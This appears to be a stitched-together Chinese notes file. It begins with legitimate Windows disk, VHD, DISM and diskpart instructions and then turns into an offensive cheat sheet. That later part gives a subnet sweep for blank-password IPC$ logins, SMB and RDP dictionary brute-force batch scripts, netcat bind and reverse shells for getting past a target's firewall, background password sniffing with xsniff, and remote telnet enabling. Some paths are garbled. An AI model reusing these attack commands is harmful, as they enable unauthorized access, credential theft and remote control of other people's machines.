这条命令是使用微软部署映像服务和管理工具（DISM）将 Windows 系统镜像应用到指定分区的核心指令。它通常用于在命令行环境下（如 Windows PE 或恢复环境）手动安装或重装 Windows 操作系统。
‌在 PowerShell 里创建 VHDX 虚拟磁盘，最直接的方法是使用 New-VHD 命令‌，需以管理员身份运行 PowerShell。‌‌

💻 基础创建命令
最简单的动态扩展 VHDX：

```powershell

New-VHD -Path "D:\VHD\test.vhdx" -SizeBytes 20GB -Dynamic

```
-Path：保存路径和文件名，扩展名 .vhdx 决定格式。
-SizeBytes：磁盘大小，支持 GB、TB 等单位。
-Dynamic：动态扩展，按需占用物理空间；加 -Fixed 则固定大小，立即占满指定容量，性能更稳。‌‌

‌
⚙️ 创建后自动挂载并格式化
一条命令完成创建、挂载、初始化为 GPT、分区并格式化为 NTFS：‌‌

```powershell

New-VHD -Path "D:\VHD\test.vhdx" -Dynamic -SizeBytes 20GB |
Mount-VHD -Passthru |
Initialize-Disk -Passthru |
New-Partition -AssignDriveLetter -UseMaximumSize |
Format-Volume -FileSystem NTFS -NewFileSystemLabel "VDISK_01" -Confirm:$false -Force

```
执行后自动分配盘符，可直接在资源管理器使用。‌‌

📋 常用参数说明
‌-BlockSizeBytes‌：设置块大小，默认 32MB。Linux 等场景建议设 1MB，节省空间。
‌-Fixed‌：固定大小磁盘，性能更好，创建即占满空间。
‌-ParentPath‌：创建差异磁盘（差分磁盘），配合 -Differencing 使用。‌‌

⚠️ 注意事项
‌必须以管理员身份运行‌，否则权限不足。
存放路径所在磁盘需有足够空间，建议放在 NTFS 卷上。
调整 VHDX 大小后，需用分区工具更新分区结构，否则可能损坏数据。
批量删除或修改操作建议先加 -WhatIf 参数预览，避免误操作。‌‌


## DISM++使用方法
```

dism /apply-image /imagefile:"E:\sources\install.wim" /index:1 /applydir:V:\

```

以下是该命令各部分的详细解析：

1. 命令结构拆解
‌dism‌

调用部署映像服务和管理工具（Deployment Image Servicing and Management）。这是 Windows 内置的高级命令行工具，用于处理 Windows 映像文件。
‌/apply-image‌

这是 DISM 的操作参数，指示工具执行“应用映像”的动作。它会将压缩的映像文件解压并部署到目标目录中，形成完整的文件系统结构。
‌/imagefile:"E:\sources\install.wim"‌

‌含义‌：指定源映像文件的路径和名称。

‌详解‌：

E: 代表当前系统中挂载的 Windows 安装介质（如 ISO 文件或 U盘）的驱动器号。在实际操作中，这个盘符可能会因环境不同而变化（如 D:、F: 等），需根据实际情况调整。
\sources\install.wim 是 Windows 安装介质的标准路径，其中 install.wim 是包含 Windows 操作系统文件的 Windows 映像格式文件。如果是较新的介质，也可能是 install.esd 格式，DISM 同样支持。
‌/index:1‌

‌含义‌：指定要应用的映像索引号。
‌详解‌：一个 .wim 或 .esd 文件中可能包含多个版本的 Windows（例如：家庭版、专业版、教育版等）。每个版本对应一个索引号。
/index:1 表示选择该文件中的第一个版本。
‌注意‌：在执行此命令前，通常建议先运行 dism /Get-WimInfo /WimFile:"E:\sources\install.wim" 来查看具体的索引号与版本的对应关系，确保安装的是你想要的系统版本（如 Windows 10/11 专业版）。
‌/applydir:V:\‌

‌含义‌：指定目标目录，即系统将要安装到的分区根目录。
‌详解‌：
V: 代表目标磁盘分区的驱动器号。在 Windows PE 或安装环境中，盘符可能与进入系统后看到的盘符不同（例如，C 盘可能在 PE 中显示为 D 盘或 V 盘）。
‌关键前提‌：在执行此命令前，必须确保 V: 盘已经过格式化（通常为 NTFS 格式），并且具有足够的空间。如果该分区未格式化或文件系统损坏，命令将会失败。
2. 使用场景与后续步骤
这条命令通常出现在以下场景中：

‌手动部署系统‌：当图形化安装程序无法工作时，技术人员通过命令行手动安装系统。
‌系统修复或重置‌：从备份的 WIM 文件中还原系统。
‌批量部署‌：在企业环境中，结合脚本批量将标准镜像部署到多台电脑。
‌重要提示：仅执行此命令不足以启动系统。‌
在成功执行 /apply-image 后，系统文件虽然已复制到 V 盘，但计算机仍然无法引导，因为缺少引导配置数据（BCD）。必须紧接着执行引导修复命令，例如：

```cmd
bcdboot V:\Windows /s S: /f UEFI
```
(假设 S: 是 EFI 系统分区，且使用的是 UEFI 启动模式)

或者对于传统 BIOS 模式：

```cmd

bcdboot V:\Windows /s V: /m

```

3. 操作建议
‌确认盘符‌：在 PE 环境中，使用 diskpart 工具的 list volume 命令仔细核对源镜像盘符（E:）和目标系统盘符（V:），避免误操作导致数据丢失。
‌管理员权限‌：DISM 命令必须以管理员身份运行。
‌耐心等待‌：应用映像的过程涉及大量小文件的解压和写入，耗时取决于硬盘速度（SSD 较快，HDD 较慢）和 CPU 性能，期间请勿中断电源或强制关闭。

diskpart手动创建
```
create vdisk file=d:\system.vhdx maximum=102400 type=expandable/fixed

select vdisk file=d:\system.vhdx
attach vdisk

list disk *
clean
convert gpt/mbr
create partition primary
format fs=ntfs quick label=***.vhdx
assign letter=z
exit


```
VHD分离
```
select vdisk file=d:\system.vhdx
detach vdisk
```


diskpart
list vdisk
加载vhd
select vdisk file=e:\@data\ghost\@back.vhdx
attach vdisk
pause
卸载vhd
::select vdisk file=e:\@data\ghost\@back.vhdx
detach vdisk
pause

## 创建与挂载 VHD
```
进入 diskpart：以管理员身份打开命令提示符，输入 diskpart 回车。
创建虚拟磁盘：create vdisk file="D:\win11.vhdx" maximum=65536 type=expandable
file= 指定保存路径，建议放非系统盘；maximum= 单位 MB；type=fixed 固定大小性能更稳，type=expandable 动态扩展更省空间。
挂载虚拟磁盘：attach vdisk，挂载后可在磁盘管理里看到，状态为“联机”。
初始化与分区：list disk 找到新磁盘编号，然后依次执行：
select disk 2
convert gpt/mbr
create partition primary
format fs=ntfs quick label="Win11_VHD"
assign letter=V
部署系统到 VHD（可选）
挂载并分区后，用 Dism 把系统镜像释放到 VHD 里：
Dism /Apply-Image /ImageFile:"H:\sources\install.wim" /Index:1 /ApplyDir:V:\ /Verify
/ImageFile: 指向 ISO 镜像里的 install.wim，/ApplyDir: 是 VHD 挂载后的盘符。
常用管理命令
查看磁盘信息：select vdisk file="D:\win11.vhdx" 然后 detail vdisk。
分离虚拟磁盘：select vdisk file="D:\win11.vhdx" 然后 detach vdisk，分离后文件保留，可复制或备份。
扩展 VHD 大小：select vdisk file="D:\win11.vhdx" 然后 expand vdisk maximum=1024000，新值必须大于原值。
压缩动态磁盘：select vdisk file="D:\win11.vhdx" 然后 compact vdisk，只对动态扩展类型有效。
```

## VHD瘦身

```
cmd
diskpart
select vdisk file="d:\@os\vdisk.vhd"
attach vdisk readonly
compact vdisk
detach vdisk
exit

```
## win10要停止的服务
```
windows search
windows event log
Background Intelligent Transfer Service
SysMain
Security Center
Shell Hardware Detection
Windows Update
```

## 阻止VHD扩展到完整大小.reg
```
Windows Registry Editor Version 5.00

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\FsDepends\Parameters]
"VirtualDiskExpandOnMount"=dword:00000004
"VirtualDiskMaxTreeDepth"=dword:00000002
"VirtualDiskNoLocalMount"=dword:00000000

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\FsDepends\Parameters\AccessControl]
"ISOMountAllowNormalUser"=dword:00000001
```
## DiskPart磁盘工具

DiskPart 是 Windows 系统内置的磁盘管理命令行工具‌，可用于管理磁盘、分区、卷和虚拟硬盘，支持创建、删除、格式化分区及分配驱动器号等操作，需以管理员权限运行 。
```
常用命令及语法

查看与选择对象

list disk：显示所有磁盘列表，包含大小、类型（基本/动态）、分区样式（MBR/GPT）。
list partition：显示当前磁盘的分区列表。
list volume：显示所有卷的信息，包括驱动器号、文件系统、状态。
select disk=n：选择指定编号的磁盘，n 为磁盘号。
select partition=n：选择指定编号的分区。
select volume=n：选择指定编号的卷。

分区与卷管理

create partition primary size=n：创建主分区，size 为大小（MB）。
create partition extended：创建扩展分区（仅 MBR 磁盘）。
create partition logical：在扩展分区内创建逻辑驱动器。
delete partition：删除当前焦点分区。
delete volume：删除当前焦点卷。
format fs=ntfs label=标签 quick：快速格式化为 NTFS 文件系统。
assign letter=X：分配驱动器号，X 为字母。
remove letter=X：移除驱动器号。

```
## 磁盘维护命令
```
clean：清除磁盘上所有分区和卷格式信息。
clean all：将磁盘每个扇区归零，彻底删除所有数据。
extend：将卷扩展到相邻的未分配空间。
shrink desired=n：缩小卷大小，n 为缩小量（MB）。
convert gpt：将空磁盘转换为 GPT 分区样式。
convert mbr：将空磁盘转换为 MBR 分区样式。
exit：退出 DiskPart 环境。
```

基础操作步骤
启动 DiskPart
按 Win+R 打开运行，输入 cmd 打开命令提示符。
或以管理员身份运行命令提示符，输入 diskpart 回车。
系统会提示是否允许更改设备，确认后即可进入 DiskPart 环境。
典型操作流程示例‌
第一步：输入 list disk 查看所有磁盘，确认目标磁盘编号。
第二步：输入 select disk=0 选择要操作的磁盘（0 为磁盘编号）。
第三步：输入 clean 清除磁盘原有分区（如需重新分区）。
第四步：输入 create partition primary size=10240 创建 10GB 主分区。
第五步：输入 format fs=ntfs label=数据盘 quick 快速格式化。
第六步：输入 assign letter=E 分配驱动器号 E。
第七步：输入 exit 退出 DiskPart。
脚本自动化使用‌
可创建文本文件编写 DiskPart 命令，每行一条命令。
使用 diskpart /s 脚本文件名.txt 批量执行。
脚本中可用 rem 开头添加注释。
使用注意事项
权限要求：必须在本机管理员组或具有类似权限的组中才能执行 DiskPart 命令。
焦点概念：DiskPart 采用焦点机制，执行命令前需先用 select 选择目标对象，命令只对当前焦点对象生效。
数据安全：clean、delete、format 等命令会删除数据，操作前务必备份重要数据。
系统限制：禁止为系统、启动或分页卷分配或移除驱动器号。
文件系统要求‌：extend 命令仅适用于 NTFS 格式的卷，其他文件系统格式会失败。


## 删掉“此电脑”里多余的网盘/虚拟盘符

这是最常见需求，比如百度网盘、WPS网盘、迅雷等装完会在“此电脑”里塞一个假盘符，删注册表键值即可。
打开注册表：按 Win + R，输入 regedit 回车。
定位路径：进入
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\MyComputer\NameSpace
或
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\MyComputer\NameSpace。

找到对应项‌：NameSpace 下的每个子项对应一个额外盘符，点一下看右侧数据，确认是哪个软件（如百度网盘的 {679F137C-3162-45da-BE3C-2F9C3D093F64}）。右键删除，重开“此电脑”验证。删之前先点一下子项、确认右侧键值对应目标软件，别删错系统项。


## 隐藏真实磁盘分区（D盘、E盘等）

若想让某个真实分区在“此电脑”里消失，更推荐用磁盘管理而非注册表，更安全、可逆，不删数据。
磁盘管理法：按 Win + R 输入 diskmgmt.msc，右键目标分区 → “更改驱动器号和路径” → “删除”。此操作仅移除盘符，数据保留，随时可重新分配。
注册表 NoDrives 法‌：若坚持用注册表，路径为
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer
新建 DWORD (32位) 值 NoDrives，按位掩码填数值（D盘=8，E盘=16，F盘=32，多盘相加），注销或重启资源管理器生效。
磁盘管理删盘符后，在地址栏手动输入 D:\ 仍能访问，只是藏了入口；注册表 NoDrives 则是让资源管理器不渲染该盘符。
操作前必看
先备份注册表：注册表编辑器里“文件” → “导出”，范围选“全部”，存到非系统盘。误删系统关键项可能导致软件报错甚至无法开机。
删软件残留的盘符：优先用软件自身的设置项关闭“在我的电脑显示”，如新版百度网盘在设置里即可取消，不必动注册表。

## 系统迁移后盘符冲突

‌系统迁移后盘符冲突‌：若因系统迁移导致盘符错乱，还需处理 HKEY_LOCAL_MACHINE\SYSTEM\MountedDevices 下的映射，此操作风险较高，务必先导出备份，只删确认属于旧硬盘的项。‌‌
系统迁移后进不了桌面，最常见的原因是引导配置或盘符没跟上，多数情况不用重装系统就能救回来。‌ 先按下面顺序排查，每一步做完都重启试试。
‌清空盘符映射残留‌：若黑屏但鼠标能动，大概率是注册表里盘符绑定旧硬盘。进PE打开注册表，加载新系统盘 Windows\System32\config\SYSTEM 文件，找到 MountedDevices，删除右侧所有 \DosDevices\C: 等值，重启后系统会重新分配盘符。‌‌


## FTP 命令：（后面有详细说明内容）

ftp的命令行格式为：

ftp －v －d －i －n －g[主机名] －v 显示远程服务器的所有响应信息。
```
－d 使用调试方式。
－n 限制ftp的自动登录，即不使用.netrc文件。
－g 取消全局文件名。
help [命令] 或 ？[命令] 查看命令说明
bye 或 quit 终止主机FTP进程，并退出FTP管理方式.
pwd 列出当前远端主机目录
put 或 send 本地文件名 [上传到主机上的文件名] 将本地一个文件传送至远端主机中
get 或 recv [远程主机文件名] [下载到本地后的文件名] 从远端主机中传送至本地主机中
mget [remote-files] 从远端主机接收一批文件至本地主机
mput local-files 将本地主机中一批文件传送至远端主机
dir 或 ls [remote-directory] [local-file] 列出当前远端主机目录中的文件.如果有本地文件，就将结果写至本地文件
ascii 设定以ASCII方式传送文件（缺省值）
bin 或 image 设定以二进制方式传送文件
bell 每完成一次文件传送，报警提示
cdup 返回上一级目录
close 中断与远程服务器的ftp会话（与open对应）
open host[port] 建立指定ftp服务器连接，可指定连接端口
delete 删除远端主机中的文件
mdelete [remote-files] 删除一批文件
mkdir directory-name 在远端主机中建立目录
rename [from] [to] 改变远端主机中的文件名
rmdir directory-name 删除远端主机中的目录
status 显示当前FTP的状态
system 显示远端主机系统类型
user user-name [password] [account] 重新以别的用户名登录远端主机
open host [port] 重新建立一个新的连接
prompt 交互提示模式
macdef 定义宏命令
lcd 改变当前本地主机的工作目录，如果缺省，就转到当前用户的HOME目录
chmod 改变远端主机的文件权限
case 当为ON时，用MGET命令拷贝的文件名到本地机器中，全部转换为小写字母
cd remote－dir 进入远程主机目录
cdup 进入远程主机目录的父目录
! 在本地机中执行交互shell，exit回到ftp环境，如!ls*.zip

```

## MYSQL 命令

mysql -h主机地址 -u用户名 －p密码 连接MYSQL；如果刚安装好MYSQL，超级用户root是没有密码的。

（例：mysql -h110.110.110.110 -Uroot -P123456
```
注：u与root可以不用加空格，其它也一样）
exit 退出MYSQL
mysqladmin -u用户名 -p旧密码 password 新密码 修改密码
grant select on 数据库.* to 用户名@登录主机 identified by "密码"; 增加新用户。（注意：和上面不同，下面的因为是MYSQL环境中的命令，所以后面都带一个分号作为命令结束符）
show databases; 显示数据库列表。刚开始时才两个数据库：mysql和test。mysql库很重要它里面有MYSQL的系统信息，我们改密码和新增用户，实际上就是用这个库进行操作。
use mysql；
show tables; 显示库中的数据表
describe 表名； 显示数据表的结构
create database 库名； 建库
use 库名；
create table 表名 （字段设定列表）； 建表
drop database 库名；
drop table 表名； 删库和删表
delete from 表名； 将表中记录清空
select * from 表名； 显示表中的记录
mysqldump --opt school>school.bbb 备份数据库：（命令在DOS的mysqlin目录下执行）；注释：将数据库school备份到school.bbb文件，school.bbb是一个文本文件，文件名任取，打开看看你会有新发现。
win2003系统下新增命令（实用部份）：
shutdown /参数 关闭或重启本地或远程主机。
参数说明：/S 关闭主机，/R 重启主机， /T 数字 设定延时的时间，范围0～180秒之间， /A取消开机，/M //IP 指定的远程主机。
例：shutdown /r /t 0 立即重启本地主机（无延时）
taskkill /参数 进程名或进程的pid 终止一个或多个任务和进程。
参数说明：/PID 要终止进程的pid，可用tasklist命令获得各进程的pid，/IM 要终止的进程的进程名，/F 强制终止进程，/T 终止指定的进程及他所启动的子进程。
tasklist 显示当前运行在本地和远程主机上的进程、服务、服务各进程的进程标识符(PID）。
参数说明：/M 列出当前进程加载的dll文件，/SVC 显示出每个进程对应的服务，无参数时就只列出当前的进程。
Linux系统下基本命令　注：要区分大小写
uname 显示版本信息（同win2K的 ver）
dir 显示当前目录文件，ls -al 显示包括隐藏文件（同win2K的 dir）
pwd 查询当前所在的目录位置
cd cd　..回到上一层目录，注意cd 与..之间有空格。cd　/返回到根目录。
cat 文件名 查看文件内容
cat >abc.txt 往abc.txt文件中写上内容。
more 文件名 以一页一页的方式显示一个文本文件。
cp 复制文件
mv 移动文件
rm 文件名 删除文件，rm -a 目录名删除目录及子目录
mkdir 目录名 建立目录
rmdir 删除子目录，目录内没有文档。
chmod 设定档案或目录的存取权限
grep 在档案中查找字符串
diff 档案文件比较
find 档案搜寻
date 日期、时间
who 查询和你使用同一台机器的人以及Login时间地点
w 查询上机者的详细资料
whoami 查看自己的帐号名称
groups 查看某人的Group
passwd 更改密码
history 查看自己下过的命令
ps 显示进程状态
kill 停止某进程
gcc 黑客通常用它来编译C语言写的文件
su 权限转换为指定使用者
telnet IP telnet连接对方主机（同win2K），当出现bash$时就说明连接成功。
ftp ftp连接上某服务器（同win2K）

```
## 批处理命令与变量
```
1：for命令及变量 基本格式
FOR /参数 %variable IN (set) DO command [command_parameters] %variable：指定一个单一字母可替换的参数，如：%i ，而指定一个变量则用：%%i ，而调用变量时用：%i% ，变量是区分大小写的（%i 不等于 %I）。
批处理每次能处理的变量从%0—%9共10个，其中%0默认给批处理文件名使用，%1默认为使用此批处理时输入的的第一个值，同理：%2—%9指输入的第2-9个值；例：net use ipipc$ pass /user:user 中ip为%1,pass为%2,user为%3
(set）：指定一个或一组文件，可使用通配符，如：（D:user.txt）和（1 1 254)(1 -1 254),{ “（1 1 254）”第一个"1"指起始值，第二个"1"指增长量，第三个"254"指结束值，即：从1到254；“（1 -1 254）”说明：即从254到1 }
command：指定对第个文件执行的命令，如：net use命令；如要执行多个命令时，命令这间加：& 来隔开
command_parameters：为特定命令指定参数或命令行开关
IN (set）：指在（set）中取值；DO command ：指执行command
参数：/L 指用增量形式{ (set）为增量形式时 }；/F 指从文件中不断取值，直到取完为止{ (set）为文件时，如（d:pass.txt）时 }。
用法举例：
@echo off
echo 用法格式：test.bat *.*.* > test.txt
for /L %%G in (1 1 254) do echo %1.%%G >>test.txt & net use \%1.%%G /user:administrator | find "命令成功完成" >>test.txt
存为test.bat 说明：对指定的一个C类网段的254个IP依次试建立administrator密码为空的IPC$连接，如果成功就把该IP存在test.txt中。
/L指用增量形式（即从1-254或254-1）；输入的IP前面三位：*.*.*为批处理默认的 %1；%%G 为变量（ip的最后一位）；& 用来隔开echo 和net use 这二个命令；| 指建立了ipc$后，在结果中用find查看是否有"命令成功完成"信息；%1.%%G 为完整的IP地址；（1 1 254) 指起始值，增长量，结止值。
@echo off
echo 用法格式：ok.bat ip
FOR /F %%i IN (D:user.dic) DO smb.exe %1 %%i D:pass.dic 200
存为：ok.exe 说明：输入一个IP后，用字典文件d:pass.dic来暴解d:user.dic中的用户密码，直到文件中值取完为止。%%i为用户名；%1为输入的IP地址（默认）。
七：
2：if命令及变量 基本格式
IF [not] errorlevel 数字 命令语句 如果程序运行最后返回一个等于或大于指定数字的退出编码，指定条件为“真”。
例：IF errorlevel 0 命令 指程序执行后返回的值为0时，就值行后面的命令；IF not errorlevel 1 命令指程序执行最后返回的值不等于1，就执行后面的命令。
0 指发现并成功执行（真）；1 指没有发现、没执行（假）。
IF [not] 字符串1==字符串2 命令语句 如果指定的文本字符串匹配（即：字符串1 等于 字符串2），就执行后面的命令。
例：“if "%2%"=="4" goto start”指：如果输入的第二个变量为4时，执行后面的命令（注意：调用变量时就%变量名%并加" "）
IF [not] exist 文件名 命令语句 如果指定的文件名存在，就执行后面的命令。
例：“if not nc.exe goto end”指：如果没有发现nc.exe文件就跳到":end"标签处。
IF [not] errorlevel 数字 命令语句 else 命令语句或 IF [not] 字符串1==字符串2 命令语句 else 命令语句或 IF [not] exist 文件名 命令语句 else 命令语句 加上：else 命令语句后指：当前面的条件不成立时，就指行else后面的命令。注意：else 必须与 if 在同一行才有效。当有del命令时需把del命令全部内容用< >括起来，因为del命令要单独一行时才能执行，用上< >后就等于是单独一行了；例如：“if exist test.txt. else echo test.txt.missing ”，注意命令中的“.”
```
## 系统外部命令

注：系统外部命令（均需下载相关工具）
```
瑞士军刀：nc.exe
参数说明：
-h 查看帮助信息
-d 后台模式
-e prog程序重定向，一但连接就执行[危险]
-i secs延时的间隔
-l 监听模式，用于入站连接
-L 监听模式，连接天闭后仍然继续监听，直到CTR+C
-n IP地址，不能用域名
-o film记录16进制的传输
-p[空格]端口 本地端口号
-r 随机本地及远程端口
-t 使用Telnet交互方式
-u UDP模式
-v 详细输出，用-vv将更详细
-w数字 timeout延时间隔
-z 将输入，输出关掉（用于扫锚时）
基本用法：
nc -nvv 192.168.0.1 80 连接到192.168.0.1主机的80端口
nc -l -p 80 开启本机的TCP 80端口并监听
nc -nvv -w2 -z 192.168.0.1 80-1024 扫锚192.168.0.1的80-1024端口
nc -l -p 5354 -t -e c:winntsystem32cmd.exe 绑定remote主机的cmdshell在remote的TCP 5354端口
nc -t -e c:winntsystem32cmd.exe 192.168.0.2 5354 梆定remote主机的cmdshell并反向连接192.168.0.2的5354端口
高级用法：
nc -L -p 80 作为蜜罐用1：开启并不停地监听80端口，直到CTR+C为止
nc -L -p 80 > c:log.txt 作为蜜罐用2：开启并不停地监听80端口，直到CTR+C，同时把结果输出到c:log.txt
nc -L -p 80 < c:honeyport.txt 作为蜜罐用3-1：开启并不停地监听80端口，直到CTR+C，并把c:honeyport.txt中内容送入管道中，亦可起到传送文件作用
type.exe c:honeyport | nc -L -p 80 作为蜜罐用3-2：开启并不停地监听80端口，直到CTR+C，并把c:honeyport.txt中内容送入管道中，亦可起到传送文件作用
本机上用：nc -l -p 本机端口
在对方主机上用：nc -e cmd.exe 本机IP -p 本机端口 *win2K
nc -e /bin/sh 本机IP -p 本机端口 *linux,unix 反向连接突破对方主机的防火墙
本机上用：nc -d -l -p 本机端口 < 要传送的文件路径及名称
在对方主机上用：nc -vv 本机IP 本机端口 > 存放文件的路径及名称 传送文件到对方主机
备 注：
| 管道命令
< 或 > 重定向命令。“<；”，例如：tlntadmn < test.txt 指把test.txt的内容赋值给tlntadmn命令
@ 表示执行@后面的命令，但不会显示出来（后台执行）；例：@dir c:winnt >> d:log.txt 意思是：后台执行dir，并把结果存在d:log.txt中
>与>>的区别 ">"指：覆盖；">>"指：保存到（添加到）。
如：@dir c:winnt >> d:log.txt和@dir c:winnt > d:log.txt二个命令分别执行二次比较看：用>>的则是把二次的结果都保存了，而用：>则只有一次的结果，是因为第二次的结果把第一次的覆盖了。
八：
扫描工具：xscan.exe
基本格式
xscan -host <；起始IP>[-<；终止IP>] <；检测项目> [其他选项] 扫锚"起始IP到终止IP"段的所有主机信息
xscan -file <；主机列表文件名> <；检测项目> [其他选项] 扫锚"主机IP列表文件名"中的所有主机信息
检测项目
-active 检测主机是否存活
-os 检测远程操作系统类型（通过NETBIOS和SNMP协议）
-port 检测常用服务的端口状态
-ftp 检测FTP弱口令
-pub 检测FTP服务匿名用户写权限
-pop3 检测POP3-Server弱口令
-smtp 检测SMTP-Server漏洞
-sql 检测SQL-Server弱口令
-smb 检测NT-Server弱口令
-iis 检测IIS编码/解码漏洞
-cgi 检测CGI漏洞
-nasl 加载Nessus攻击脚本
-all 检测以上所有项目
其它选项
-i 适配器编号 设置网络适配器，<；适配器编号>可通过"-l"参数获取
-l 显示所有网络适配器
-v 显示详细扫描进度
-p 跳过没有响应的主机
-o 跳过没有检测到开放端口的主机
-t 并发线程数量，并发主机数量 指定最大并发线程数量和并发主机数量，默认数量为100,10
-log 文件名 指定扫描报告文件名 （后缀为：TXT或HTML格式的文件）
用法示例
xscan -host 192.168.1.1-192.168.255.255 -all -active -p　检测192.168.1.1-192.168.255.255网段内主机的所有漏洞，跳过无响应的主机
xscan -host 192.168.1.1-192.168.255.255 -port -smb -t 150 -o 检测192.168.1.1-192.168.255.255网段内主机的标准端口状态，NT弱口令用户，最大并发线程数量为150，跳过没有检测到开放端口的主机
xscan -file hostlist.txt -port -cgi -t 200,5 -v -o 检测“hostlist.txt”文件中列出的所有主机的标准端口状态，CGI漏洞，最大并发线程数量为200，同一时刻最多检测5台主机，显示详细检测进度，跳过没有检测到开放端口的主机
九：
命令行方式嗅探器： xsniff.exe
可捕获局域网内FTP/SMTP/POP3/HTTP协议密码
参数说明
-tcp 输出TCP数据报
-udp 输出UDP数据报
-icmp 输出ICMP数据报
-pass 过滤密码信息
-hide 后台运行
-host 解析主机名
-addr IP地址 过滤IP地址
-port 端口 过滤端口
-log 文件名 将输出保存到文件
-asc 以ASCII形式输出
-hex 以16进制形式输出
用法示例
xsniff.exe -pass -hide -log pass.log 后台运行嗅探密码并将密码信息保存在pass.log文件中
xsniff.exe -tcp -udp -asc -addr 192.168.1.1 嗅探192.168.1.1并过滤tcp和udp信息并以ASCII格式输出
终端服务密码破解： tscrack.exe
参数说明
-h 显示使用帮助
-v 显示版本信息
-s 在屏幕上打出解密能力
-b 密码错误时发出的声音
-t 同是发出多个连接（多线程）
-N Prevent System Log entries on targeted server
-U 卸载移除tscrack组件
-f 使用－f后面的密码
-F 间隔时间（频率）
-l 使用－l后面的用户名
-w 使用－w后面的密码字典
-p 使用－p后面的密码
-D 登录主页面
用法示例
tscrack 192.168.0.1 -l administrator -w pass.dic 远程用密码字典文件暴破主机的administrator的登陆密码
tscrack 192.168.0.1 -l administrator -p 123456 用密码123456远程登陆192.168.0.1的administrator用户
@if not exist ipcscan.txt goto noscan
@for /f "tokens=1 delims= " %%i in (3389.txt) do call hack.bat %%i
nscan
@echo 3389.txt no find or scan faild
（①存为3389.bat) （假设现有用SuperScan或其它扫锚器扫到一批开有3389的主机IP列表文件3389.txt)
3389.bat意思是：从3389.txt文件中取一个IP，接着运行hack.bat
@if not exist tscrack.exe goto noscan
@tscrack %1 -l administrator -w pass.dic >>rouji.txt
:noscan
@echo tscrack.exe no find or scan faild
（②存为hack.bat) （运行3389.bat就OK，且3389.bat、hack.bat、3389.txt、pass.dic与tscrack.exe在同一个目录下；就可以等待结果了）
hack.bat意思是：运行tscrack.exe用字典暴破3389.txt中所有主机的administrator密码，并将破解结果保存在rouji.txt文件中。
其它
Shutdown.exe
Shutdown IP地址 t:20 20秒后将对方NT自动关闭（Windows 2003系统自带工具，在Windows2000下用进就得下载此工具才能用。在前面Windows 2003 DOS命令中有详细介绍。）
fpipe.exe (TCP端口重定向工具） 在第二篇中有详细说明（端口重定向绕过防火墙）
fpipe -l 80 -s 1029 -r 80 当有人扫锚你的80端口时，他扫到的结果会完全是的主机信息
Fpipe -l 23 -s 88 -r 23 目标IP 把本机向目标IP发送的23端口Telnet请求经端口重定向后，就通过88端口发送到目标IP的23端口。（与目标IP建立Telnet时本机就用的88端口与其相连接）然后：直接Telnet 127.0.0.1（本机IP）就连接到目标IP的23端口了。
OpenTelnet.exe （远程开启telnet工具）
opentelnet.exe IP 帐号　密码　ntlm认证方式　Telnet端口 （不需要上传ntlm.exe破坏微软的身份验证方式）直接远程开启对方的telnet服务后，就可用telnet ip 连接上对方。
NTLM认证方式：0：不使用NTLM身份验证；1：先尝试NTLM身份验证，如果失败，再使用用户名和密码；2：只使用NTLM身份验证。
ResumeTelnet.exe (OpenTelnet附带的另一个工具）
resumetelnet.exe IP　帐号　密码 用Telnet连接完对方后，就用这个命令将对方的Telnet设置还原，并同时关闭Telnet服务。
FTP命令详解
FTP命令是Internet用户使用最频繁的命令之一，熟悉并灵活应用FTP的内部命令，可以大大方便使用者，并收到事半功倍之效。如果你想学习使用进行后台FTP下载，那么就必须学习FTP指令。
FTP的命令行格式为：
ftp -v -d -i -n -g [主机名] ，其中
-v 显示远程服务器的所有响应信息
-n 限制ftp的自动登录，即不使用；.n etrc文件；
-d 使用调试方式；
-g 取消全局文件名。
FTP使用的内部命令如下（中括号表示可选项）：
1.![cmd[args]]：在本地机中执行交互shell，exit回到ftp环境，如：！ls*.zip
2.$ macro-ame[args]：执行宏定义macro-name。
3.account[password]：提供登录远程系统成功后访问系统资源所需的补充口令。
4.append local-file[remote-file]：将本地文件追加到远程系统主机，若未指定远程系统文件名，则使用本地文件名。
5.ascii：使用ascii类型传输方式。
6.bell：每个命令执行完毕后计算机响铃一次。
7.bin：使用二进制文件传输方式。
8.bye：退出ftp会话过程。
9.case：在使用mget时，将远程主机文件名中的大写转为小写字母。
10. cd remote-dir：进入远程主机目录。
11.cdup：进入远程主机目录的父目录。
12.chmod mode file-name：将远程主机文件file-name的存取方式设置为mode，如：chmod 777 a.out。
13.close：中断与远程服务器的ftp会话（与open对应）。
14 .cr：使用asscii方式传输文件时，将回车换行转换为回行。
15.delete remote-file：删除远程主机文件。
16.debug[debug-value]：设置调试方式， 显示发送至远程主机的每条命令，如：deb up 3，若设为0，表示取消debug。
17.dir[remote-dir][local-file]：显示远程主机目录，并将结果存入本地文件。
18.disconnection：同close。
19.form format：将文件传输方式设置为format，缺省为file方式。
20.get remote-file[local-file]：将远程主机的文件remote-file传至本地硬盘的local-file。
21.glob：设置mdelete，mget，mput的文件名扩展，缺省时不扩展文件名，同命令行的-g参数。
22.hash：每传输1024字节，显示一个hash符号（#）。
23.help[cmd]：显示ftp内部命令cmd的帮助信息，如：help get。
24.idle[seconds]：将远程服务器的休眠计时器设为[seconds]秒。
25.image：设置二进制传输方式（同binary）。
26.lcd[dir]：将本地工作目录切换至dir。
27. ls[remote-dir][local-file]：显示远程目录remote-dir， 并存入本地文件local-file。
28.macdef macro-name：定义一个宏，遇到macdef下的空行时，宏定义结束。
29.mdelete[remote-file]：删除远程主机文件。
30.mdir remote-files local-file：与dir类似，但可指定多个远程文件，如 ：mdir *.o.*.zipoutfile。
31.mget remote-files：传输多个远程文件。
32.mkdir dir-name：在远程主机中建一目录。
33.mls remote-file local-file：同nlist，但可指定多个文件名。
34.mode[modename]：将文件传输方式设置为modename， 缺省为stream方式。
35.modtime file-name：显示远程主机文件的最后修改时间。
36.mput local-file：将多个文件传输至远程主机。
37.newer file-name：如果远程机中file-name的修改时间比本地硬盘同名文件的时间更近，则重传该文件。
38.nlist[remote-dir][local-file]：显示远程主机目录的文件清单，并存入本地硬盘的local-file。
